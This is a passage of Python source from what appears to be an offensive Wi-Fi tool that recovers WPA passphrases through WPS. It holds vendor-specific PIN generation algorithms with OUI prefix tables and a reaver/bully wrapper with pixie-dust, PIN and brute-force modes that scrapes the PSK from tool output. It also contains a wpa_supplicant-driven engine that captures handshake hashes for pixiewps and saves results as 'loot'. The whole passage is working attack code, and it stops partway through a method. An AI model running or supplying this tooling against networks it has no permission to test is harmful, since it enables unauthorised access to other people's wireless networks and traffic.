    "98765432", "10101010", "13579246", "24681357", "12344321", "12340000",
]


def wps_pin_candidates(bssid: str, ssid: str = "") -> List[str]:
    """Heuristic WPS PIN candidates derived from the BSSID and defaults."""
    cands: List[str] = []

    def add(p: str) -> None:
        p = str(p)
        if p.isdigit() and len(p) == 8 and p not in cands:
            cands.append(p)

    for p in WPS_DEFAULT_PINS:
        add(p)
    try:
        b = re.sub(r"[^0-9a-fA-F]", "", bssid)
        for src in (b[-6:], b[-8:], b[:6]):
            if not src:
                continue
            for base in (src, str(int(src, 16))):
                digits = re.sub(r"\D", "", base)
                if not digits:
                    continue
                for ln in (7, 6, 4):
                    if len(digits) >= ln:
                        d7 = digits[-ln:].ljust(7, "0")[:7]
                        add(d7 + str(wps_checksum(d7)))
                        add(digits[-ln:].ljust(8, "0")[:8])
    except Exception:
        pass
    # SSID numeric suffixes
    for m in re.finditer(r"(\d{4,8})", ssid or ""):
        d = m.group(1)
        if len(d) == 7:
            add(d + str(wps_checksum(d)))
        add(d[:8].ljust(8, "0"))
    return cands


def parse_wash(out: str) -> List[Dict[str, Any]]:
    rows: List[Dict[str, Any]] = []
    for line in out.splitlines():
        m = re.match(r"^([0-9A-Fa-f:]{17})\s+(\S+)\s+(-?\d+)\s+(\S+)\s+(\S+)\s+(.*?)\s{2,}(.+)$", line.strip())
        if not m:
            continue
        rows.append({
            "bssid": m.group(1).lower(),
            "channel": m.group(2),
            "rssi": m.group(3),
            "wps": m.group(4),
            "locked": m.group(5).lower() in ("yes", "locked", "true"),
            "vendor": m.group(6).strip(),
            "ssid": m.group(7).strip(),
        })
    return rows


def wps_scan(mon: str, seconds: int = 30) -> List[Dict[str, Any]]:
    if not has("wash"):
        warn("wash not installed (pkg install reaver)")
        return []
    out = ""
    for extra in ([], ["--ignore-fcs"]):
        p = popen_bg(["wash", "-i", mon, "-s"] + extra, root=True,
                     logfile=LOG_DIR / "wash.log", stdout_pipe=True)
        t0 = time.time()
        buf: List[str] = []
        try:
            with Spinner("WPS scan (%ss)" % seconds):
                while time.time() - t0 < seconds:
                    if p.stdout:
                        r = p.stdout.readline()
                        if r:
                            buf.append(r.decode("utf-8", "replace"))
                    if p.poll() is not None and time.time() - t0 > 2:
                        break
                    time.sleep(0.05)
        finally:
            stop_proc(p)
        out = "".join(buf)
        if out.strip():
            break
    return parse_wash(out)


def stream_process(args: Sequence[str], root: bool = True, timeout: Optional[float] = None,
                   quiet: bool = False) -> Tuple[int, str]:
    """Run a command, echo its output dimmed, return (rc, full_output)."""
    cmd = rootify(args) if root else list(args)
    log("stream: " + " ".join(map(str, args)), "CMD")
    try:
        p = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                             stdin=subprocess.DEVNULL, text=True, bufsize=1)
    except FileNotFoundError as e:
        return 127, str(e)
    lines: List[str] = []
    start = time.time()
    try:
        assert p.stdout is not None
        for line in p.stdout:
            lines.append(line)
            if not quiet:
                sys.stdout.write("  " + paint(line.rstrip()[:200], A.GRAY) + "\n")
                sys.stdout.flush()
            if timeout and time.time() - start > timeout:
                stop_proc(p)
                lines.append("[timeout]\n")
                break
        p.wait(timeout=5)
    except KeyboardInterrupt:
        stop_proc(p)
        lines.append("[interrupted]\n")
    return (p.returncode if p.returncode is not None else -1), "".join(lines)


WPS_PIN_RE = re.compile(r"WPS PIN:\s*'?\s*(\d{4,8})", re.I)
WPS_PSK_RE = re.compile(r"WPA PSK:\s*'([^']*)'", re.I)
WPS_PSK_RE2 = re.compile(r"(?:PSK|passphrase)\s*[:=]\s*'?([^'\n\r]+)", re.I)


def scrape_wps_result(out: str) -> Dict[str, str]:
    res: Dict[str, str] = {}
    m = WPS_PIN_RE.search(out)
    if m:
        res["pin"] = m.group(1)
    m = WPS_PSK_RE.search(out)
    if m:
        res["psk"] = m.group(1)
    else:
        m = WPS_PSK_RE2.search(out)
        if m:
            res["psk"] = m.group(1).strip()
    return res


def wps_attack(mon: str, bssid: str, channel: Optional[int] = None,
               mode: str = "pixie", pin: Optional[str] = None,
               timeout: int = 600, ssid: str = "",
               use_bully: bool = False) -> Dict[str, Any]:
    """Run a WPS attack with reaver (or bully). Returns {ok, pin, psk, output}."""
    bssid = mac_s(mac_b(bssid)).lower()
    tool = "bully" if (use_bully and has("bully")) else "reaver"
    if not has(tool):
        return {"ok": False, "error": "%s not installed (pkg install reaver pixiewps)" % tool,
                "output": ""}
    cmd = [tool, "-i", mon, "-b", bssid]
    if channel:
        cmd += ["-c", str(channel)]
    if tool == "reaver":
        if mode == "pixie":
            cmd += ["-K", "1", "-vv", "--no-nacks"]
        elif mode == "pin":
            if not pin:
                return {"ok": False, "error": "pin required", "output": ""}
            cmd += ["-p", str(pin), "-vv", "--no-nacks"]
        else:  # brute
            cmd += ["-vv", "--no-nacks", "-d", "1", "-t", "5"]
    else:
        cmd += ["-v", "-d", "1", "-t", "5"]
        if mode == "pixie":
            cmd += ["-D"]
    rc, out = stream_process(cmd, root=True, timeout=timeout)
    res = scrape_wps_result(out)
    res["ok"] = bool(res.get("psk"))
    res["rc"] = rc
    res["output"] = out
    if res.get("psk") and not ssid:
        res["ssid"] = ""
    return res


# =====================================================================
#  WPS PIN algorithm engine  (OneShot-Extended port)
# =====================================================================

class MacAddr:
    """MAC address with int + str views (the PIN algorithms need both)."""

    def __init__(self, mac: Any):
        if isinstance(mac, int):
            self._INT = mac
            self._STR = self._int2mac(mac)
        else:
            self._STR = str(mac).replace("-", ":").replace(".", ":").upper()
            self._INT = int(self._STR.replace(":", ""), 16)

    @staticmethod
    def _int2mac(v: int) -> str:
        h = hex(v).split("x")[-1].upper().zfill(12)
        return ":".join(h[i:i + 2] for i in range(0, 12, 2))

    @property
    def STRING(self) -> str:
        return self._STR

    @property
    def INTEGER(self) -> int:
        return self._INT

    def __int__(self) -> int:
        return self._INT

    def __str__(self) -> str:
        return self._STR

    def __iadd__(self, other: int):
        self._INT += int(other)
        self._STR = self._int2mac(self._INT)
        return self

    def __isub__(self, other: int):
        self._INT -= int(other)
        self._STR = self._int2mac(self._INT)
        return self

    def __repr__(self) -> str:
        return "MacAddr(%s / %s)" % (self._STR, self._INT)


class WpsPinGen:
    """The full offline WPS PIN generation algorithm set.

    Covers MAC-derived PINs (24/28/32-bit, D-Link, ASUS, Airocon) and the
    static default PINs shipped by many router vendors, plus the BSSID
    prefix -> vendor table used to pick the right algorithm.
    """

    ALGO_MAC, ALGO_EMPTY, ALGO_STATIC = 0, 1, 2

    ALGOS = {
        "pin24": {"name": "24-bit PIN", "mode": 0, "gen": lambda m: m.INTEGER & 0xFFFFFF},
        "pin28": {"name": "28-bit PIN", "mode": 0, "gen": lambda m: m.INTEGER & 0xFFFFFFF},
        "pin32": {"name": "32-bit PIN", "mode": 0, "gen": lambda m: m.INTEGER % 0x100000000},
        "pinDLink": {"name": "D-Link PIN", "mode": 0, "gen": lambda m: WpsPinGen._pinDLink(m)},
        "pinDLink1": {"name": "D-Link PIN +1", "mode": 0, "gen": lambda m: WpsPinGen._pinDLink1(m)},
        "pinASUS": {"name": "ASUS PIN", "mode": 0, "gen": lambda m: WpsPinGen._pinASUS(m)},
        "pinAirocon": {"name": "Airocon Realtek", "mode": 0, "gen": lambda m: WpsPinGen._pinAirocon(m)},
        "pinEmpty": {"name": "Empty PIN", "mode": 1, "gen": lambda m: ""},
        "pinCisco": {"name": "Cisco", "mode": 2, "gen": lambda m: 1234567},
        "pinBrcm1": {"name": "Broadcom 1", "mode": 2, "gen": lambda m: 2017252},
        "pinBrcm2": {"name": "Broadcom 2", "mode": 2, "gen": lambda m: 4626484},
        "pinBrcm3": {"name": "Broadcom 3", "mode": 2, "gen": lambda m: 7622990},
        "pinBrcm4": {"name": "Broadcom 4", "mode": 2, "gen": lambda m: 6232714},
        "pinBrcm5": {"name": "Broadcom 5", "mode": 2, "gen": lambda m: 1086411},
        "pinBrcm6": {"name": "Broadcom 6", "mode": 2, "gen": lambda m: 3195719},
        "pinAirc1": {"name": "Airocon 1", "mode": 2, "gen": lambda m: 3043203},
        "pinAirc2": {"name": "Airocon 2", "mode": 2, "gen": lambda m: 7141225},
        "pinDSL2740R": {"name": "DSL-2740R", "mode": 2, "gen": lambda m: 6817554},
        "pinRealtek1": {"name": "Realtek 1", "mode": 2, "gen": lambda m: 9566146},
        "pinRealtek2": {"name": "Realtek 2", "mode": 2, "gen": lambda m: 9571911},
        "pinRealtek3": {"name": "Realtek 3", "mode": 2, "gen": lambda m: 4856371},
        "pinUpvel": {"name": "Upvel", "mode": 2, "gen": lambda m: 2085483},
        "pinUR814AC": {"name": "UR-814AC", "mode": 2, "gen": lambda m: 4397768},
        "pinUR825AC": {"name": "UR-825AC", "mode": 2, "gen": lambda m: 529417},
        "pinOnlime": {"name": "Onlime", "mode": 2, "gen": lambda m: 9995604},
        "pinEdimax": {"name": "Edimax", "mode": 2, "gen": lambda m: 3561153},
        "pinThomson": {"name": "Thomson", "mode": 2, "gen": lambda m: 6795814},
        "pinHG532x": {"name": "HG532x", "mode": 2, "gen": lambda m: 3425928},
        "pinH108L": {"name": "H108L", "mode": 2, "gen": lambda m: 9422988},
        "pinONO": {"name": "CBN ONO", "mode": 2, "gen": lambda m: 9575521},
    }

    # vendor OUI prefixes -> algorithm
    PREFIXES = {
        "pin24": ("04BF6D", "0E5D4E", "107BEF", "14A9E3", "28285D", "2A285D", "32B2DC", "381766", "404A03", "4E5D4E", "5067F0", "5CF4AB", "6A285D", "8E5D4E", "AA285D", "B0B2DC", "C86C87", "CC5D4E", "CE5D4E", "EA285D", "E243F6", "EC43F6", "EE43F6", "F2B2DC", "FCF528", "FEF528", "4C9EFF", "0014D1", "D8EB97", "1C7EE5", "84C9B2", "FC7516", "14D64D", "9094E4", "BCF685", "C4A81D", "00664B", "087A4C", "14B968", "2008ED", "346BD3", "4CEDDE", "786A89", "88E3AB", "D46E5C", "E8CD2D", "EC233D", "ECCB30", "F49FF3", "20CF30", "90E6BA", "E0CB4E", "D4BF7F4", "F8C091", "001CDF", "002275", "08863B", "00B00C", "081075", "C83A35", "0022F7", "001F1F", "00265B", "68B6CF", "788DF7", "BC1401", "202BC1", "308730", "5C4CA9", "62233D", "623CE4", "623DFF", "6253D4", "62559C", "626BD3", "627D5E", "6296BF", "62A8E4", "62B686", "62C06F", "62C61F", "62C714", "62CBA8", "62CDBE", "62E87B", "6416F0", "6A1D67", "6A233D", "6A3DFF", "6A53D4", "6A559C", "6A6BD3", "6A96BF", "6A7D5E", "6AA8E4", "6AC06F", "6AC61F", "6AC714", "6ACBA8", "6ACDBE", "6AD15E", "6AD167", "721D67", "72233D", "723CE4", "723DFF", "7253D4", "72559C", "726BD3", "727D5E", "7296BF", "72A8E4", "72C06F", "72C61F", "72C714", "72CBA8", "72CDBE", "72D15E", "72E87B", "0026CE", "9897D1", "E04136", "B246FC", "E24136", "00E020", "5CA39D", "D86CE9", "DC7144", "801F02", "E47CF9", "000CF6", "00A026", "A0F3C1", "647002", "B0487A", "F81A67", "F8D111", "34BA9A", "B4944E"),
        "pin28": ("200BC7", "4846FB", "D46AA8", "F84ABF"),
        "pin32": ("000726", "D8FEE3", "FC8B97", "1062EB", "1C5F2B", "48EE0C", "802689", "908D78", "E8CC18", "2CAB25", "10BF48", "14DAE9", "3085A9", "50465D", "5404A6", "C86000", "F46D04", "3085A9", "801F02"),
        "pinDLink": ("14D64D", "1C7EE5", "28107B", "84C9B2", "A0AB1B", "B8A386", "C0A0BB", "CCB255", "FC7516", "0014D1", "D8EB97"),
        "pinDLink1": ("0018E7", "00195B", "001CF0", "001E58", "002191", "0022B0", "002401", "00265A", "14D64D", "1C7EE5", "340804", "5CD998", "84C9B2", "B8A386", "C8BE19", "C8D3A3", "CCB255", "0014D1"),
        "pinASUS": ("049226", "04D9F5", "08606E", "0862669", "107B44", "10BF48", "10C37B", "14DDA9", "1C872C", "1CB72C", "2C56DC", "2CFDA1", "305A3A", "382C4A", "38D547", "40167E", "50465D", "54A050", "6045CB", "60A44C", "704D7B", "74D02B", "7824AF", "88D7F6", "9C5C8E", "AC220B", "AC9E17", "B06EBF", "BCEE7B", "C860007", "D017C2", "D850E6", "E03F49", "F0795978", "F832E4", "00072624", "0008A1D3", "00177C", "001EA6", "00304FB", "00E04C0", "048D38", "081077", "081078", "081079", "083E5D", "10FEED3C", "181E78", "1C4419", "2420C7", "247F20", "2CAB25", "3085A98C", "3C1E04", "40F201", "44E9DD", "48EE0C", "5464D9", "54B80A", "587BE906", "60D1AA21", "64517E", "64D954", "6C198F", "6C7220", "6CFDB9", "78D99FD", "7C2664", "803F5DF6", "84A423", "88A6C6", "8C10D4", "8C882B00", "904D4A", "907282", "90F65290", "94FBB2", "A01B29", "A0F3C1E", "A8F7E00", "ACA213", "B85510", "B8EE0E", "BC3400", "BC9680", "C891F9", "D00ED90", "D084B0", "D8FEE3", "E4BEED", "E894F6F6", "EC1A5971", "EC4C4D", "F42853", "F43E61", "F46BEF", "F8AB05", "FC8B97", "7062B8", "78542E", "C0A0BB8C", "C412F5", "C4A81D", "E8CC18", "EC2280", "F8E903F4"),
        "pinAirocon": ("0007262F", "000B2B4A", "000EF4E7", "001333B", "00177C", "001AEF", "00E04BB3", "02101801", "0810734", "08107710", "1013EE0", "2CAB25C7", "788C54", "803F5DF6", "94FBB2", "BC9680", "F43E61", "FC8B97"),
        "pinEmpty": ("E46F13", "EC2280", "58D56E", "1062EB", "10BEF5", "1C5F2B", "802689", "A0AB1B", "74DADA", "9CD643", "68A0F6", "0C96BF", "20F3A3", "ACE215", "C8D15E", "000E8F", "D42122", "3C9872", "788102", "7894B4", "D460E3", "E06066", "004A77", "2C957F", "64136C", "74A78E", "88D274", "702E22", "74B57E", "789682", "7C3953", "8C68C8", "D476EA", "344DEA", "38D82F", "54BE53", "709F2D", "94A7B7", "981333", "CAA366", "D0608C"),
        "pinCisco": ("001A2B", "00248C", "002618", "344DEB", "7071BC", "E06995", "E0CB4E", "7054F5"),
        "pinBrcm1": ("ACF1DF", "BCF685", "C8D3A3", "988B5D", "001AA9", "14144B", "EC6264"),
        "pinBrcm2": ("14D64D", "1C7EE5", "28107B", "84C9B2", "B8A386", "BCF685", "C8BE19"),
        "pinBrcm3": ("14D64D", "1C7EE5", "28107B", "B8A386", "BCF685", "C8BE19", "7C034C"),
        "pinBrcm4": ("14D64D", "1C7EE5", "28107B", "84C9B2", "B8A386", "BCF685", "C8BE19", "C8D3A3", "CCB255", "FC7516", "204E7F", "4C17EB", "18622C", "7C03D8", "D86CE9"),
        "pinBrcm5": ("14D64D", "1C7EE5", "28107B", "84C9B2", "B8A386", "BCF685", "C8BE19", "C8D3A3", "CCB255", "FC7516", "204E7F", "4C17EB", "18622C", "7C03D8", "D86CE9"),
        "pinBrcm6": ("14D64D", "1C7EE5", "28107B", "84C9B2", "B8A386", "BCF685", "C8BE19", "C8D3A3", "CCB255", "FC7516", "204E7F", "4C17EB", "18622C", "7C03D8", "D86CE9"),
        "pinAirc1": ("181E78", "40F201", "44E9DD", "D084B0"),
        "pinAirc2": ("84A423", "8C10D4", "88A6C6"),
        "pinDSL2740R": ("00265A", "1CBDB9", "340804", "5CD998", "84C9B2", "FC7516"),
        "pinRealtek1": ("0014D1", "000C42", "000EE8"),
        "pinRealtek2": ("007263", "E4BEED"),
        "pinRealtek3": ("08C6B3",),
        "pinUpvel": ("784476", "D4BF7F0", "F8C091"),
        "pinUR814AC": ("D4BF7F60",),
        "pinUR825AC": ("D4BF7F5",),
        "pinOnlime": ("D4BF7F", "F8C091", "144D67", "784476", "0014D1"),
        "pinEdimax": ("801F02", "00E04C"),
        "pinThomson": ("002624", "4432C8", "88F7C7", "CC03FA"),
        "pinHG532x": ("00664B", "086361", "087A4C", "0C96BF", "14B968", "2008ED", "2469A5", "346BD3", "786A89", "88E3AB", "9CC172", "ACE215", "D07AB5", "CCA223", "E8CD2D", "F80113", "F83DFF"),
        "pinH108L": ("4C09B4", "4CAC0A", "84742A4", "9CD24B", "B075D5", "C864C7", "DC028E", "FCC897"),
        "pinONO": ("5C353B", "DC537C"),
    }

    # ---- checksum -----------------------------------------------------
    @staticmethod
    def checksum(pin: int) -> int:
        """Standard WSC PIN check digit."""
        accum = 0
        while pin:
            accum += 3 * (pin % 10)
            pin //= 10
            accum += pin % 10
            pin //= 10
        return (10 - accum % 10) % 10

    # ---- MAC-derived algorithms --------------------------------------
    @staticmethod
    def _pinDLink(mac: MacAddr) -> int:
        nic = mac.INTEGER & 0xFFFFFF
        pin = nic ^ 0x55AA55
        pin ^= (((pin & 0xF) << 4) + ((pin & 0xF) << 8) + ((pin & 0xF) << 12)
                + ((pin & 0xF) << 16) + ((pin & 0xF) << 20))
        pin %= int(10e6)
        if pin < int(10e5):
            pin += ((pin % 9) * int(10e5)) + int(10e5)
        return pin

    @staticmethod
    def _pinDLink1(mac: MacAddr) -> int:
        mac += 1
        return WpsPinGen._pinDLink(mac)

    @staticmethod
    def _pinASUS(mac: MacAddr) -> int:
        b = [int(x, 16) for x in str(mac).split(":")]
        pin = ""
        for i in range(7):
            pin += str((b[i % 6] + b[5]) % (10 - (i + b[1] + b[2] + b[3] + b[4] + b[5]) % 7))
        return int(pin)

    @staticmethod
    def _pinAirocon(mac: MacAddr) -> int:
        b = [int(x, 16) for x in str(mac).split(":")]
        return (((b[0] + b[1]) % 10)
                + (((b[5] + b[0]) % 10) * 10)
                + (((b[4] + b[5]) % 10) * 100)
                + (((b[3] + b[4]) % 10) * 1000)
                + (((b[2] + b[3]) % 10) * 10000)
                + (((b[1] + b[2]) % 10) * 100000)
                + (((b[0] + b[1]) % 10) * 1000000))

    # ---- selection / generation --------------------------------------
    @classmethod
    def suggest(cls, bssid: str) -> List[str]:
        """Which algorithms match this BSSID's vendor prefix."""
        mac = bssid.replace(":", "").replace("-", "").upper()
        out = []
        for algo_id, prefixes in cls.PREFIXES.items():
            for p in prefixes:
                if mac.startswith(p):
                    out.append(algo_id)
                    break
        return out

    def generate(self, algo: str, bssid: str) -> str:
        if algo not in self.ALGOS:
            raise ValueError("unknown WPS PIN algorithm: %s" % algo)
        mac = MacAddr(bssid)
        pin = self.ALGOS[algo]["gen"](mac)
        if algo == "pinEmpty":
            return pin
        pin = int(pin) % 10000000
        return (str(pin) + str(self.checksum(pin))).zfill(8)

    def suggested(self, bssid: str) -> List[Dict[str, str]]:
        """All likely PINs [{id, name, pin}] for this BSSID."""
        out = []
        for algo_id in self.suggest(bssid):
            algo = self.ALGOS[algo_id]
            name = algo["name"]
            if algo["mode"] == self.ALGO_STATIC:
                name = "Static PIN - " + name
            out.append({"id": algo_id, "name": name,
                        "pin": self.generate(algo_id, bssid)})
        return out

    def likely(self, bssid: str) -> Optional[str]:
        pins = self.suggested(bssid)
        return pins[0]["pin"] if pins else None

    def all_pins(self, bssid: str) -> List[str]:
        """Suggested PINs + a small set of classic defaults (deduped)."""
        out: List[str] = []

        def add(p: str) -> None:
            p = str(p)
            if p and p not in out:
                out.append(p)

        for item in self.suggested(bssid):
            add(item["pin"])
        for p in WPS_DEFAULT_PINS:
            add(p)
        return out

    def prompt_pin(self, bssid: str) -> Optional[str]:
        """Show the suggested PIN list and let the user pick one."""
        pins = self.suggested(bssid)
        if not pins:
            return None
        if len(pins) == 1:
            info("the only probable PIN: %s (%s)" % (pins[0]["pin"], pins[0]["name"]))
            return pins[0]["pin"]
        info("generated PINs for %s:" % bssid)
        rows = []
        for i, p in enumerate(pins, 1):
            rows.append([str(i), paint(p["pin"], A.BYELLOW, A.BOLD), p["name"]])
        table(["#", "PIN", "ALGORITHM"], rows, "wps pin candidates")
        while True:
            try:
                ans = input(paint("  select PIN # (empty = skip): ", A.BOLD)).strip()
            except EOFError:
                return None
            if ans == "":
                return None
            if ans.isdigit() and 1 <= int(ans) <= len(pins):
                return pins[int(ans) - 1]["pin"]
            warn("invalid number")


# =====================================================================
#  WPS over wpa_supplicant  (no monitor mode, no reaver)
# =====================================================================

SESSIONS_DIR = BASE_DIR / "sessions"
PIXIEWPS_DIR = BASE_DIR / "pixiewps"
REPORTS_DIR = BASE_DIR / "reports"
KILLED_FILE = BASE_DIR / "killed_processes.json"


def wps_ensure_dirs() -> None:
    for d in (SESSIONS_DIR, PIXIEWPS_DIR, REPORTS_DIR):
        try:
            d.mkdir(parents=True, exist_ok=True)
        except Exception:
            pass


class PixieCreds:
    """WPS handshake material scraped from wpa_supplicant's debug output."""

    FIELDS = ("PKE", "PKR", "E_HASH1", "E_HASH2", "AUTHKEY", "E_NONCE", "R_NONCE", "BSSID")

    def __init__(self) -> None:
        self.clear()

    def clear(self) -> None:
        for f in self.FIELDS:
            setattr(self, f, "")

    def complete(self) -> bool:
        return all(getattr(self, f) for f in self.FIELDS)

    def command(self, full_range: bool = False) -> List[str]:
        cmd = ["pixiewps",
               "--pke", self.PKE, "--pkr", self.PKR,
               "--e-hash1", self.E_HASH1, "--e-hash2", self.E_HASH2,
               "--authkey", self.AUTHKEY,
               "--e-nonce", self.E_NONCE, "--r-nonce", self.R_NONCE,
               "--e-bssid", self.BSSID,
               "--mode", "1,2,3,4,5"]
        if full_range:
            cmd.append("--force")
        return cmd

    def run(self, show: bool = False, full_range: bool = False) -> Optional[str]:
        if not has("pixiewps"):
            bad("pixiewps is not installed  (pkg install pixiewps)")
            return None
        cmd = self.command(full_range)
        step("running pixiewps ...")
        if show:
            print(paint("  " + " ".join(cmd), A.GRAY))
        p = run(cmd, timeout=300)
        out = (p.stdout or "") + (p.stderr or "")
        if out:
            print(paint(out.rstrip(), A.GRAY))
        if p.returncode == 0:
            for line in out.splitlines():
                if "[+]" in line and "WPS pin" in line:
                    pin = line.split(":")[-1].strip()
                    if pin == "<empty>":
                        pin = "''"
                    return pin
        return None


class WpsStatus:
    """State of one WPS exchange."""

    def __init__(self) -> None:
        self.STATUS = ""          # WSC_NACK / WPS_FAIL / WPS_TIMEOUT / GOT_PSK
        self.LAST_M = 0
        self.ESSID = ""
        self.BSSID = ""
        self.PSK = ""
        self.LOCKED = False

    def clear(self) -> None:
        self.__init__()


class WpsSession:
    """WPS PIN / null-pin / PBC / pixie-dust engine on top of wpa_supplicant.

    Talks to a normal managed-mode interface through wpa_supplicant's
    control socket and parses its debug output - no monitor mode needed.
    """

    def __init__(self, iface: str, verbose: bool = False,
                 show_pixie: bool = False, pixie_force: bool = False,
                 pixie_dust: bool = False, null_pin: bool = False,
                 delay: float = 0.0, timeout: float = 60.0,
                 loot: Optional[Loot] = None, write: bool = False) -> None:
        self.iface = iface
        self.verbose = verbose
        self.show_pixie = show_pixie
        self.pixie_force = pixie_force
        self.pixie_dust = pixie_dust
        self.null_pin = null_pin
        self.delay = delay
        self.timeout = timeout
        self.loot = loot
        self.write = write

        self.status = WpsStatus()
        self.pixie = PixieCreds()
        self.proc: Optional[subprocess.Popen] = None
        self.disconnect_count = 0
        self._pixie_tried = False

        wps_ensure_dirs()
        self.tempdir = Path(tempfile.mkdtemp(prefix="wipwn-wps-"))
        self.conf = self.tempdir / "wpa.conf"
        self.conf.write_text(
            "ctrl_interface=%s\nctrl_interface_group=root\nupdate_config=1\n" % self.tempdir,
            encoding="utf-8")
        self.ctrl_path = self.tempdir / iface
        self.sock_path = str(self.tempdir / "res.sock")
        self.sock = socket.socket(socket.AF_UNIX, socket.SOCK_DGRAM)
        self.sock.bind(self.sock_path)
        self.sock.settimeout(5.0)
        self._start()

    # ---- process / socket plumbing ------------------------------------
    def _start(self) -> bool:
        info("starting wpa_supplicant on %s ..." % self.iface)
        cmd = ["wpa_supplicant", "-K", "-d", "-Dnl80211,wext,hostapd,wired",
               "-i%s" % self.iface, "-c%s" % self.conf]
        try:
            full = cmd if is_root() else rootify(cmd)
            self.proc = subprocess.Popen(full, stdout=subprocess.PIPE,
                                         stderr=subprocess.STDOUT, text=True,
                                         bufsize=1)
        except Exception as e:
            bad("could not start wpa_supplicant: %s" % e)
            return False
        t0 = time.time()
        while time.time() - t0 < 20:
            if self.ctrl_path.exists():
                return True
            if self.proc.poll() is not None:
                try:
                    tail = (self.proc.stdout.read() if self.proc.stdout else "") or ""
                except Exception:
                    tail = ""
                bad("wpa_supplicant exited: %s" % tail.strip()[:300])
                return False
            time.sleep(0.1)
        bad("wpa_supplicant control interface did not show up")
        return False

    def _restart(self) -> bool:
        self._stop_proc()
        try:
            if self.ctrl_path.exists():
                self.ctrl_path.unlink()
        except OSError:
            pass
        return self._start()

    def _stop_proc(self) -> None:
        if self.proc is not None:
            try:
                self.proc.terminate()
                self.proc.wait(timeout=2)
            except Exception:
                try:
                    self.proc.kill()
                except Exception:
                    pass
            try:
                if self.proc.stdout:
                    self.proc.stdout.close()
            except Exception:
                pass
            self.proc = None

    def close(self) -> None:
        try:
            self.sock.close()
        except Exception:
            pass
        self._stop_proc()
        try:
            shutil.rmtree(self.tempdir, ignore_errors=True)
        except Exception:
            pass

    def __del__(self) -> None:
        try:
            self.close()
        except Exception:
            pass

    def _send(self, command: str) -> None:
        self.sock.sendto(command.encode(), str(self.ctrl_path))

    def _dial(self, command: str) -> str:
        self._send(command)
        try:
            data, _ = self.sock.recvfrom(4096)
            return data.decode("utf-8", "replace")
        except (socket.timeout, OSError):
            return ""

    def _drain(self) -> None:
        if not self.proc or not self.proc.stdout:
            return
        try:
            import select as _sel
            while True:
                r, _, _ = _sel.select([self.proc.stdout], [], [], 0.05)
                if not r:
                    break
                if not self.proc.stdout.readline():
                    break
        except Exception:
            pass

    # ---- output parsing ----------------------------------------------
    @staticmethod
    def _hex(line: str) -> str:
        parts = line.split(":", 3)
        if len(parts) < 3:
            return ""
        return parts[2].replace(" ", "").upper()

    def _handle_line(self, line: str, pbc_mode: bool = False) -> bool:
        if not line:
            return False
        line = line.rstrip("\n")
        if self.verbose:
            print(paint(line[:220], A.GRAY))
        if line.startswith("WPS: "):
            return self._handle_wps(line)
        return self._handle_states(line, pbc_mode)

    def _pixie_data(self, attr: str, line: str, expected_len: int) -> None:
        hx = self._hex(line)
        if len(hx) != expected_len:
            return
        setattr(self.pixie, attr, hx)
        if self.show_pixie:
            info("%s: %s" % (attr, hx))

    def _handle_wps(self, line: str) -> bool:
        if "M2D" in line:
            warn("received WPS message M2D - this AP is not accepting PINs right now")
            self.status.STATUS = "WPS_FAIL"
            self.status.LOCKED = True
            return False

        if "Building Message M" in line:
            try:
                n = int(line.split("Building Message M")[1].split()[0])
            except Exception:
                n = 0
            self.status.LAST_M = n
            info("sending WPS message M%d" % n)
        elif "Received M" in line:
            try:
                n = int(line.split("Received M")[1].split()[0])
            except Exception:
                n = 0
            self.status.LAST_M = n
            ok("received WPS message M%d" % n)
            if n == 5:
                info("first half of the PIN is valid")
        elif "Received WSC_NACK" in line:
            self.status.STATUS = "WSC_NACK"
            warn("received WSC NACK")
            if self.status.LAST_M < 3:
                self.status.LOCKED = True
                return False
            bad("wrong PIN")
        elif "Enrollee Nonce" in line and "hexdump" in line:
            self._pixie_data("E_NONCE", line, 32)
        elif "Registrar Nonce" in line and "hexdump" in line:
            self._pixie_data("R_NONCE", line, 32)
        elif "DH own Public Key" in line and "hexdump" in line:
            self._pixie_data("PKR", line, 384)
        elif "DH peer Public Key" in line and "hexdump" in line:
            self._pixie_data("PKE", line, 384)
        elif "AuthKey" in line and "hexdump" in line:
            self._pixie_data("AUTHKEY", line, 64)
        elif "E-Hash1" in line and "hexdump" in line:
            self._pixie_data("E_HASH1", line, 64)
        elif "E-Hash2" in line and "hexdump" in line:
            self._pixie_data("E_HASH2", line, 64)
        elif "Network Key" in line and "hexdump" in line:
            hx = self._hex(line)
            try:
                self.status.PSK = bytes.fromhex(hx).decode("utf-8", "replace").rstrip("\x00")
            except Exception:
                self.status.PSK = hx
            self.status.STATUS = "GOT_PSK"
        return True

    @staticmethod
    def _decode_essid(line: str) -> str:
        try:
            raw = "'".join(line.split("'")[1:-1])
            return raw.encode("latin1", "replace").decode("unicode_escape").encode(
                "latin1", "replace").decode("utf-8", "replace")
        except Exception:
            return ""

    def _handle_states(self, line: str, pbc_mode: bool) -> bool:
        if ": State: " in line and "-> SCANNING" in line:
            self.status.STATUS = "scanning"
            info("scanning ...")
        elif "WPS-FAIL" in line and self.status.STATUS != "":
            self.status.STATUS = "WPS_FAIL"
            warn("wpa_supplicant returned WPS-FAIL")
        elif "Trying to authenticate with" in line:
            self.status.STATUS = "authenticating"
            if "SSID" in line:
                self.status.ESSID = self._decode_essid(line)
            info("authenticating ...")
        elif "Authentication response" in line:
            ok("authenticated")
        elif "Trying to associate with" in line:
            self.status.STATUS = "associating"
            if "SSID" in line:
                self.status.ESSID = self._decode_essid(line)
            info("associating with AP ...")
        elif "Associated with" in line and self.iface in line:
            bssid = line.split()[-1].upper()
            if self.status.ESSID:
                ok("associated with %s (SSID: %s)" % (bssid, self.status.ESSID))
            else:
                ok("associated with %s" % bssid)
        elif "EAPOL: txStart" in line:
            self.status.STATUS = "eapol_start"
            info("sending EAPOL-Start ...")
        elif "EAP entering state IDENTITY" in line:
            ok("received identity request")
        elif "using real identity" in line:
            info("sending identity response ...")
        elif "WPS-TIMEOUT" in line:
            self.status.STATUS = "WPS_TIMEOUT"
        elif "NL80211_CMD_DEL_STATION" in line:
            self.disconnect_count += 1
            if self.disconnect_count == 5:
                warn("got NL80211 DEL_STATION too many times - interference or AP too far")
        elif pbc_mode and "selected BSS " in line:
            bssid = line.split("selected BSS ")[-1].split()[0].upper()
            self.status.BSSID = bssid
            info("selected AP: %s" % bssid)
        return True

    # ---- one WPS exchange --------------------------------------------
    def _wps_connection(self, bssid: Optional[str] = None, pin: Optional[str] = None,
                        pbc_mode: bool = False, retry_on_lock: bool = False) -> bool:
        while True:
            self.pixie.clear()
            self.status.clear()
            self._drain()
